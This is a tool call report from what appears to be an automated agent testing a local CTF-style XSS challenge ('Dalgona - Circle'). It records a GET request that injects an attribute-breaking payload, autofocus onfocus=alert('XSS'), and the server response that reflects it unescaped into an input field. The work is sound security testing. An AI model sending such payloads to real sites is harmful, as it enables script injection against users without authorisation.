# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_autofocus_onfocus_xss
- **Call ID**: 3JCuZqMgkuBycZKTiHrAt47ETgN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=" autofocus onfocus=alert('XSS')//
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32847/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32847/page)
[info] request packet (230 bytes):
GET /page?name=%22+autofocus+onfocus%3Dalert%28%27XSS%27%29%2F%2F HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32847 is open
[info] dns: 95ns, connect: 174.182µs, server: 196.050859ms, total: 199.160804ms
[info] response: HTTP/1.0 200 OK (body size: 929)
[info] response packet [size:1084] saved to /home/djx/yakit-projects/temp/http-response-681900198.txt
[info] response packet (1084 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 01:43:49 GMT
Content-Length: 929


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=alert('XSS')//">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
